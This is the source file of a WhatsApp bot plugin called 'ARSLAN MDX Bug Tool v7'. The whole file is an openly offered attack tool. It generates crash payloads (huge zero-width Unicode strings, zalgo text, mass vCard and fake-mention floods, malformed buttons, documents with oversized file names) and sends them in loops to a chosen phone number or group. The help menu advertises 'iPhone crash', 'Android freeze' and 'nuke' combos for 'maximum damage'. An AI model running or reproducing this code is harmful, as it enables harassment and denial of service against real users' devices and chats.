/**
 * ═══════════════════════════════════════════════════════════
 *  🐛 BUG.JS — ARSLAN MDX Bug Tool v7.0
 *  ESM | ctx-based | Premium UI | 15 methods | Glitch cmd
 * ═══════════════════════════════════════════════════════════
 */

import { delay, generateWAMessageFromContent, proto } from "@whiskeysockets/baileys";
import { logger } from "../utils/logger.js";

const log = {
  bug: (...a) => logger.info(...a),
  ok:  (...a) => logger.success(...a),
  err: (...a) => logger.error(...a),
};

// ════════════════════════════════════════════════════════════
//  COOLDOWN
// ════════════════════════════════════════════════════════════
const cooldowns = new Map();
const COOLDOWN_MS = 3000;

function checkCooldown(id) {
  const now = Date.now();
  if (cooldowns.has(id)) {
    const diff = now - cooldowns.get(id);
    if (diff < COOLDOWN_MS) return Math.ceil((COOLDOWN_MS - diff) / 1000);
  }
  cooldowns.set(id, now);
  return 0;
}

// ════════════════════════════════════════════════════════════
//  PAYLOAD GENERATORS
// ════════════════════════════════════════════════════════════

// 1. Unicode crash pool — 24 invisible zero-width chars
const UPOOL = [
  "​","‌","‍","⁠","﻿","­",
  "᠎","͏","ᅟ","ᅠ","឴","឵",
  "ㅤ","\u0000","‎","‏","‪","‬",
  " "," ","⁪","⁫","⁬","⁭",
];
const crashStr = (n = 9999) =>
  Array.from({ length: n }, (_, i) => UPOOL[i % UPOOL.length]).join("");

// 2. Glitch text characters
const GLITCH_COMBINING = [
  "̀","́","̂","̃","̈","̇",
  "̲","̳","̴","̿","̐","̑",
  "̒","̓","̔","̕","̚","̥",
  "̦","̧","̨","̮","̯","̰",
];

function glitchChar(char, intensity = 15) {
  let result = char;
  for (let i = 0; i < intensity; i++) {
    result += GLITCH_COMBINING[Math.floor(Math.random() * GLITCH_COMBINING.length)];
  }
  return result;
}

function makeGlitchText(text = "ARSLAN MDX", intensity = 15) {
  return text.split("").map(c => c === " " ? " " : glitchChar(c, intensity)).join("");
}

// 3. VCard flood — 500 contacts
const vcardBulk = (n = 500) =>
  Array.from({ length: n }, (_, i) => ({
    vcard: [
      "BEGIN:VCARD","VERSION:3.0",
      `FN:ARSLAN_${String(i).padStart(4,"0")}`,
      "ORG:ArslaTechs Bug;",
      `TEL;type=CELL;waid=923${String(i).padStart(9,"0")}:+923${String(i).padStart(9,"0")}`,
      `EMAIL:bug${i}@arslanmd.pk`,
      "END:VCARD",
    ].join("\n"),
    displayName: `ARSLAN_${String(i).padStart(4,"0")}`,
  }));

// 4. Fake mention jids — 1024
const fakeJids = (n = 1024) =>
  Array.from({ length: n }, (_, i) =>
    `923${String(i).padStart(9,"0")}@s.whatsapp.net`
  );

// 5. Poll — 20 options
const pollPayload = () => ({
  poll: {
    name: "⚡ ARSLAN MDX — ArslaTechs",
    values: Array.from({ length: 20 }, (_, i) => `${crashStr(50)}BUG_${i}`),
    selectableCount: 20,
  },
});

// 6. Location spam — random Lahore coords
const locPayload = () => ({
  location: {
    degreesLatitude:  31.5204 + Math.random() * 0.09,
    degreesLongitude: 74.3587 + Math.random() * 0.09,
    name: crashStr(500) + "⚡ ARSLAN MDX",
    address: "Lahore, Pakistan",
  },
});

// 7. Blank sticker (1×1 WebP)
const blankWebp = Buffer.from(
  "UklGRlYAAABXRUJQVlA4IEoAAADQAQCdASoBAAEAAUAmJZQCdAEO/gHOAAD++P///////////////////////wA=",
  "base64"
);

// 8. Button crash — 20 unsupported buttons
const buttonCrash = () => ({
  viewOnceMessage: {
    message: {
      buttonsMessage: {
        contentText: crashStr(200),
        footerText: "ArslaTechs",
        buttons: Array.from({ length: 20 }, (_, i) => ({
          buttonId: `btn_${i}_${crashStr(50)}`,
          buttonText: { displayText: `${crashStr(50)}BUG_${i}` },
          type: 1,
        })),
        headerType: 1,
      },
    },
  },
});

// 9. Reaction emojis
const REACTIONS = ["💀","☠️","🤯","💥","⚡","🔥","❌","⛔","🚫","💣","👿","🫠","🤬","😈","🧨"];

// 10. Document crash — giant filename
const docCrash = () => ({
  document: blankWebp,
  mimetype: "application/octet-stream",
  fileName: crashStr(500) + ".exe",
  caption: crashStr(1000),
});

// 11. Audio crash — blank mp3 header
const silentAudio = Buffer.from("AAAAAAAA", "base64");
const audioCrash = () => ({
  audio: silentAudio,
  mimetype: "audio/mpeg",
  ptt: false,
});

// 12. Glitch messages — 100 combining-char zalgo texts
const GLITCH_TEXTS = [
  "ARSLAN MDX", "ArslaTechs", "BUG TOOL", "CRASH", "ERROR",
  "SYSTEM FAILURE", "OVERFLOW", "MEMORY DUMP", "KERNEL PANIC",
  "SEGFAULT", "EXCEPTION", "FATAL ERROR", "ABORT", "CORE DUMP",
];

function makeGlitchBatch(n = 100) {
  return Array.from({ length: n }, (_, i) => {
    const base = GLITCH_TEXTS[i % GLITCH_TEXTS.length];
    const intensity = 10 + Math.floor(Math.random() * 20);
    return makeGlitchText(base, intensity) + "\n" + crashStr(200);
  });
}

// ════════════════════════════════════════════════════════════
//  SEND HELPERS
// ════════════════════════════════════════════════════════════
const sendCrash = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, { text: crashStr(9999) });
    await delay(150);
  }
};

const sendVcard = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, {
      contacts: { displayName: "⚡ ARSLAN MDX", contacts: vcardBulk(500) },
    });
    await delay(300);
  }
};

const sendMention = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    const jids = fakeJids(1024);
    await sock.sendMessage(jid, {
      text: crashStr(500) + jids.map(j => "@" + j.split("@")[0]).join(" "),
      mentions: jids,
    });
    await delay(300);
  }
};

const sendPoll = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, pollPayload());
    await delay(200);
  }
};

const sendLoc = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, locPayload());
    await delay(100);
  }
};

const sendSticker = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, { sticker: blankWebp, mimetype: "image/webp", isAnimated: false });
    await delay(200);
  }
};

const sendButton = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, { ...buttonCrash() });
    await delay(200);
  }
};

const sendReact = async (sock, jid, msgKey, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, {
      react: { text: REACTIONS[i % REACTIONS.length], key: msgKey },
    });
    await delay(60);
  }
};

const sendDoc = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, docCrash());
    await delay(200);
  }
};

const sendGlitch = async (sock, jid, n) => {
  const batch = makeGlitchBatch(n);
  for (const text of batch) {
    await sock.sendMessage(jid, { text });
    await delay(100);
  }
};

// ════════════════════════════════════════════════════════════
//  PREMIUM UI
// ════════════════════════════════════════════════════════════
const D = "─────────────────────";
const F = `\n> 💫 _Powered By *ARSLAN MD* | ArslaTechs_ 💫`;

const helpMenu = (prefix) =>
`╔═══════════════════════╗
║  ⚡ *ARSLAN MDX BUG TOOL v7* ⚡  ║
╚═══════════════════════╝

> 🔴 *CRASH ATTACKS*
> ${D}
> 🧨 \`${prefix}bug crash\` — Unicode 9999 crash
> 📇 \`${prefix}bug vcard\` — 500 VCard flood
> 👥 \`${prefix}bug mention\` — 1024 fake mentions
> 🗳️ \`${prefix}bug poll\` — 20-option poll flood
> 📍 \`${prefix}bug loc\` — Location spam
> 🖼️ \`${prefix}bug sticker\` — Sticker spam
> 🔘 \`${prefix}bug button\` — Button crash
> 💢 \`${prefix}bug react\` — Reaction flood
> 📄 \`${prefix}bug doc\` — Document crash

> 🟣 *GLITCH ATTACK*
> ${D}
> 🌀 \`${prefix}bug glitch\` — 100 glitch messages

> 🟡 *COMBO ATTACKS*
> ${D}
> 🥶 \`${prefix}bug freeze\` — Android freeze combo
> 🍎 \`${prefix}bug ios\` — iPhone crash combo
> 👥 \`${prefix}bug group\` — Group crash attack

> 🔴 *NUKE*
> ${D}
> 💥 \`${prefix}bug nuke\` — ALL attacks combined!

> ⚙️ *USAGE*
> ${D}
> • \`${prefix}bug crash\` → targets sender
> • \`${prefix}bug crash @tag\` → @mention
> • \`${prefix}bug crash 923xxxxxxxx\` → by number
> • Reply karo kisi pe + \`${prefix}bug crash\`
> • \`${prefix}bug nuke @tag 5\` → 5 rounds
${F}`;

const attackUI = (method, icon, target, rounds, note) =>
`> ${icon} *${method}*
> ${D}
> 🎯 *Target:* \`${target}\`
> 🔁 *Rounds:* ${rounds}
> ⚡ *Status:* Launching...
> 📌 ${note}
${F}`;

const doneUI = (method, icon, target, rounds) =>
`> ${icon} *${method} — DONE!*
> ${D}
> 🎯 *Target:* \`${target}\`
> ✅ *Rounds:* ${rounds} completed
> 💣 Attack delivered!
${F}`;

const errUI = (msg) =>
`> ❌ *Error*
> ${D}
> \`${msg}\`
${F}`;

// ════════════════════════════════════════════════════════════
//  COMMAND META
// ════════════════════════════════════════════════════════════
const CMD = {
  crash:   { icon: "🧨", label: "Unicode Crash",    note: "9999 invisible chars/round"       },
  vcard:   { icon: "📇", label: "VCard Flood",       note: "500 contacts/round"               },
  mention: { icon: "👥", label: "Mention Flood",     note: "1024 fake jids/round"             },
  poll:    { icon: "🗳️", label: "Poll Flood",        note: "20 crash-string options/poll"     },
  loc:     { icon: "📍", label: "Location Spam",     note: "Random coords + crash name"       },
  sticker: { icon: "🖼️", label: "Sticker Spam",      note: "Blank WebP spam"                 },
  button:  { icon: "🔘", label: "Button Crash",      note: "20 unsupported buttons"           },
  react:   { icon: "💢", label: "Reaction Flood",    note: "15 emoji rapid fire"              },
  doc:     { icon: "📄", label: "Document Crash",    note: "9999-char filename + caption"     },
  glitch:  { icon: "🌀", label: "Glitch Flood",      note: "100 zalgo combining-char messages"},
  freeze:  { icon: "🥶", label: "Android Freeze",    note: "Crash+Loc+Sticker+Doc combo"      },
  ios:     { icon: "🍎", label: "iOS Crash",         note: "Mention+Crash+VCard+Poll combo"   },
  nuke:    { icon: "💥", label: "FULL NUKE",         note: "ALL methods — maximum damage"     },
  group:   { icon: "👥", label: "Group Crash",       note: "Multi-method group attack"        },
};

const DEFAULTS = {
  crash: 10, vcard: 3, mention: 5, poll: 5, loc: 10,
  sticker: 10, button: 5, react: 20, doc: 5,
  glitch: 100, freeze: 15, ios: 8, nuke: 3, group: 3,
};

// ════════════════════════════════════════════════════════════
//  RESOLVE TARGET — always has sender fallback
// ════════════════════════════════════════════════════════════
function resolveTarget(ctx) {
  const m = ctx.msg?.message || {};

  // 1. @mention
  const ctxInfo =
    m.extendedTextMessage?.contextInfo ||
    m.imageMessage?.contextInfo ||
    m.videoMessage?.contextInfo ||
    m.audioMessage?.contextInfo ||
    m.documentMessage?.contextInfo;

  const mentioned = ctxInfo?.mentionedJid;
  if (mentioned?.length) return mentioned[0];

  // 2. quoted participant
  const quoted = ctxInfo?.participant || ctxInfo?.remoteJid;
  if (quoted && !quoted.endsWith("@g.us")) return quoted;

  // 3. number — handles +92 307 xxxxxxx (spaced/formatted)
  const args = ctx.args || [];
  const numStr = args.slice(1).join("").replace(/[^\d]/g, "");
  if (numStr.length >= 7 && numStr.length <= 15) return numStr + "@s.whatsapp.net";

  const numArg = args.find(a => /^\d{7,15}$/.test(a));
  if (numArg) return numArg + "@s.whatsapp.net";

  // 4. fallback — sender khud
  return ctx.sender;
}

// ════════════════════════════════════════════════════════════
//  PLUGIN EXPORT
// ════════════════════════════════════════════════════════════
export const pluginName = {
  name: "bug",
  aliases: ["bugger", "wa-bug", "wabug"],

  async run(ctx) {
    const { sock, msg, prefix, sender } = ctx;
    const from = msg.key.remoteJid;
    const sub  = (ctx.args?.[0] || "").toLowerCase().trim();

    // cooldown
    const wait = checkCooldown(sender);
    if (wait) {
      return ctx.reply(`> ⏳ *Cooldown!*\n> ${D}\n> ${wait}s baad try karo.\n${F}`);
    }

    // menu
    if (!sub || sub === "menu" || sub === "help") {
      return ctx.reply(helpMenu(prefix));
    }

    // ── GROUP CRASH ───────────────────────────────────────────
    if (sub === "group") {
      const link = (ctx.args || []).find(a => a.includes("chat.whatsapp.com/"));
      const nArg = (ctx.args || []).find(a => /^\d{1,2}$/.test(a));
      const n    = Math.min(parseInt(nArg) || DEFAULTS.group, 10);
      if (!link) {
        return ctx.reply(`> 👥 *Group Crash*\n> ${D}\n> Invite link do:\n> \`${prefix}bug group https://chat.whatsapp.com/xxx\`\n${F}`);
      }
      try {
        await ctx.react("⏳");
        const code = link.split("chat.whatsapp.com/")[1].trim();
        const info = await sock.groupGetInviteInfo(code);
        const gJid = info.id;
        log.bug(`group → ${gJid} x${n}`);
        await ctx.reply(attackUI("Group Crash", "👥", info.subject, n, "Multi-method group attack"));
        for (let i = 0; i < n; i++) {
          await sendCrash(sock, gJid, 3);
          await sendVcard(sock, gJid, 1);
          await sendMention(sock, gJid, 2);
          await sendPoll(sock, gJid, 2);
          await sendGlitch(sock, gJid, 10);
          await delay(400);
        }
        await ctx.react("✅");
        return ctx.reply(doneUI("Group Crash", "👥", info.subject, n));
      } catch (e) {
        log.err("group:", e.message);
        await ctx.react("❌");
        return ctx.reply(errUI(e.message));
      }
    }

    // unknown → help
    if (!CMD[sub]) return ctx.reply(helpMenu(prefix));

    // resolve target
    const target  = resolveTarget(ctx);
    const display = target.replace("@s.whatsapp.net","").replace("@g.us","");

    // round count
    const roundArg = (ctx.args || [])
      .slice(1)
      .filter(a => /^\d{1,2}$/.test(a) && parseInt(a) >= 1 && parseInt(a) <= 50)
      .pop();
    const n = sub === "glitch"
      ? 100  // glitch always 100
      : Math.min(parseInt(roundArg) || DEFAULTS[sub], 50);

    const { icon, label, note } = CMD[sub];

    try {
      await ctx.react("⏳");
      log.bug(`${sub} → ${target} x${n}`);
      await ctx.reply(attackUI(label, icon, display, n, note));

      switch (sub) {

        case "crash":
          await sendCrash(sock, target, n);
          break;

        case "vcard":
          await sendVcard(sock, target, n);
          break;

        case "mention":
          await sendMention(sock, target, n);
          break;

        case "poll":
          await sendPoll(sock, target, n);
          break;

        case "loc":
          await sendLoc(sock, target, n);
          break;

        case "sticker":
          await sendSticker(sock, target, n);
          break;

        case "button":
          await sendButton(sock, target, n);
          break;

        case "react":
          await sendReact(sock, from, msg.key, n);
          break;

        case "doc":
          await sendDoc(sock, target, n);
          break;

        case "glitch":
          await sendGlitch(sock, target, 100);
          break;

        case "freeze":
          // Android freeze — 4 method combo
          await sendCrash(sock, target, n);
          await sendLoc(sock, target, 5);
          await sendSticker(sock, target, 5);
          await sendDoc(sock, target, 3);
          await sendGlitch(sock, target, 20);
          break;

        case "ios":
          // iOS crash — 4 method combo
          await sendMention(sock, target, Math.ceil(n / 2));
          await sendCrash(sock, target, Math.ceil(n / 2));
          await sendVcard(sock, target, 2);
          await sendPoll(sock, target, 3);
          await sendGlitch(sock, target, 20);
          break;

        case "nuke": {
          const r = Math.min(n, 10);
          for (let i = 0; i < r; i++) {
            log.bug(`💥 nuke ${i+1}/${r}`);
            await sendCrash(sock, target, 5);
            await sendVcard(sock, target, 1);
            await sendMention(sock, target, 2);
            await sendPoll(sock, target, 2);
            await sendLoc(sock, target, 3);
            await sendSticker(sock, target, 2);
            await sendButton(sock, target, 2);
            await sendDoc(sock, target, 2);
            await sendGlitch(sock, target, 10);
            await sendReact(sock, from, msg.key, 10);
            await delay(400);
          }
          break;
        }
      }

      await ctx.react("✅");
      await ctx.reply(doneUI(label, icon, display, n));
      log.ok(`${sub} done → ${target}`);

    } catch (e) {
      log.err(`bug ${sub}:`, e.message);
      await ctx.react("❌");
      await ctx.reply(errUI(e.message));
    }
  },
};
